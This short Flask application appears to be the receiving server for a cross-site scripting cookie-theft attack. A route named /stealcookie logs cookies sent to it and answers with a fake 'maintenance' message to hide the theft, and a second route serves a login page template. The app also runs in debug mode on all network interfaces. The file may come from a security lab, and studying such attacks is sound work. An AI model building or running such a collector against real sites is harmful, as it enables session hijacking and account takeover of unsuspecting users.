from flask import Flask, request, render_template

app = Flask(__name__)


@app.route('/stealcookie')
def search():
    cookie = request.args.get('cookie')
    print(cookie)

    return "Server down for maintenance! Please try again later..."


@app.route("/login")
def login():
    return render_template("login_js.html")


if __name__ == '__main__':
    app.run(host="0.0.0.0", debug=True, port=5000)
